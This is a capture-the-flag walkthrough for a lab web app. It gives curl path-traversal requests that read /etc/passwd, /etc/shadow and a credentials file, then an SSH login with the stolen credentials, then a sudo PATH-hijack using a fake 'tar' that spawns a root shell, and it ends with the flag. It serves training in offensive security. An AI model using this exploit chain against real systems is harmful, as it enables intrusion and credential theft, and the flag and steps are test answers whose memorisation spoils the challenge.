Challenge: SecureCorp Defence Training Portal
Difficulty: Medium
Category: Web Exploitation + Linux Privilege Escalation


🚀 Step-by-Step Exploitation
🔹 Step 1 — Access the Application
1.1 Open web application:

http://127.0.0.1

1.2 Login using deafult credentials:

Username: admin
Password: admin@123

1.3 Successful login redirects to:

http://127.0.0.1/app.php?page=home

💡 Note the page parameter in the URL - this is our attack vector

🔹 Step 2 — Test for Local File Inclusion (LFI)

2.1 Test basic path traversal:

curl -s "http://127.0.0.1/app.php?page=../../../etc/passwd"

2.2 Response:

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...

✅ Success! LFI vulnerability confirmed - we can read system files.

2.3 Test reading other sensitive files:

# Try /etc/shadow (may fail due to permissions)
curl -s "http://127.0.0.1/app.php?page=../../../etc/shadow"

# Try web config files
curl -s "http://127.0.0.1/app.php?page=../../../var/www/html/config/db.php"

🔹 Step 3 — Hunt for Credentials

3.1 Enumerate common credential file locations:

# Try web root config
curl -s "http://127.0.0.1/app.php?page=../../config/db.php"

# Try etc directory
curl -s "http://127.0.0.1/app.php?page=../../../etc/hosts"

# Try hidden directories
curl -s "http://127.0.0.1/app.php?page=../../../etc/.secrets/credentials.txt"

3.2 Found credentials file:

curl -s "http://127.0.0.1/app.php?page=../../../etc/.secrets/credentials.txt"

The Hint of this location already in site.

![Hint](image.png)

3.3 Response:

# SecureCorp Internal - Database Credentials
# Location: /etc/.secrets/credentials.txt
# Access: Requires path traversal via LFI

# SSH Credentials for 'dev' user:
username: dev
password: dev@123

# Database config (for reference):
db_host=localhost
db_name=securecorp
db_user=dev
db_pass=dev@123

✅ Credentials extracted!

SSH Username: dev
SSH Password: dev@123

🎯 Vulnerability: Sensitive credentials stored in world-readable file at /etc/.secrets/credentials.txt

🔹 Step 4 — Gain SSH Access

4.1 Connect via SSH:

ssh dev@192.168.25.138
# Password: dev@123

4.2 Alternative using sshpass:

sshpass -p 'dev@123' ssh -o StrictHostKeyChecking=no dev@192.168.25.138

4.3 Verify access:

$ whoami
dev

$ id
uid=1001(dev) gid=1001(dev) groups=1001(dev)

$ pwd
/home/dev

$ ls -la
total 20
drwxr-x--- 2 dev  dev  4096 Apr 12 03:36 .
drwxr-xr-x 3 root root 4096 Apr 12 03:36 ..
-rw-r--r-- 1 dev  dev   220 Apr 12 03:36 .bashrc
-rw-r--r-- 1 dev  dev   377 Apr 12 03:36 .profile

🔹 Step 5 — Enumerate Sudo Privileges

5.1 Check sudo permissions:

sudo -l

5.2 Output:
![SSH](image-1.png)

🎯 Key Finding: User dev can execute /usr/local/bin/backup.sh as root without password.


🔹 Step 6 — Analyze Vulnerable Script

6.1 View the backup script:

cat /usr/local/bin/backup.sh

6.2 Script contents:

#!/bin/bash
# Backup script - runs with sudo
# VULNERABLE: Uses 'tar' without absolute path
tar -czf /tmp/backup_$(date +%Y%m%d_%H%M%S).tar.gz /home/dev

6.3 Vulnerability analysis:

![Vuln](image-2.png)

6.4 Understand the exploit:

When backup.sh runs:
1. It calls: tar -czf /tmp/backup.tar.gz /home/dev
2. System searches $PATH for 'tar' executable
3. If we place malicious 'tar' in /tmp and put /tmp first in PATH
4. Our malicious tar runs INSTEAD of /bin/tar
5. Since script runs via sudo, our tar runs as ROOT

🔹 Step 7 — Exploit PATH Hijacking

7.1 Create malicious tar binary:

# Create malicious tar script that spawns root shell
echo '/bin/bash -p' > /tmp/tar

# Make it executable
chmod +x /tmp/tar

# Verify
cat /tmp/tar
# Output: /bin/bash -p

7.2 Hijack the PATH environment variable:

# Prepend /tmp to PATH (highest priority)
export PATH=/tmp:$PATH

7.3 Execute vulnerable script with sudo:

sudo /usr/local/bin/backup.sh

7.4 Verify root access:

pwd 

7.5 Go to /root folder

cd /root

7.6 Read the flag:

cat flag.txt

![Flag](image-3.png)

Flag: 2ed1d4f0848ecd5bf0517fb94b0b66dc
